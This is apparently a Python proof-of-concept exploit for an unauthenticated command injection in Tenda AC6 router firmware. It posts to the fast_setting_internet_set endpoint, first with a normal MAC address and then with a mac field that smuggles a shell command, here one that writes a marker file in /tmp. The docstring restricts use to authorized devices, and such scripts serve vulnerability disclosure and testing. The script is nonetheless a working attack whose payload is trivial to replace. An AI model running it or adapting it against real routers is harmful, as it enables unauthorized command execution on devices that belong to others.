#!/usr/bin/env python3
"""Tenda AC6 V15.03.05.16 - unauthenticated command injection via
fast_setting_internet_set.  Control run uses a legal MAC; trigger writes a marker
file in /tmp.  Only use against a device you own / are authorized to test.
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"
MARKER = "/tmp/ac6-wan-marker"


def post(body):
    data = urllib.parse.urlencode(body).encode()
    req = urllib.request.Request(BASE + "/goform/fast_setting_internet_set", data,
                                 {"Content-Type": "application/x-www-form-urlencoded"})
    with urllib.request.urlopen(req, timeout=10) as r:
        print(r.status, r.read(120))


if __name__ == "__main__":
    print("control:")
    post({"netWanType": "0", "cloneType": "2", "mac": "00:11:22:33:44:55"})
    print("trigger:")
    post({"netWanType": "0", "cloneType": "2",
          "mac": f"1;touch {MARKER};"})
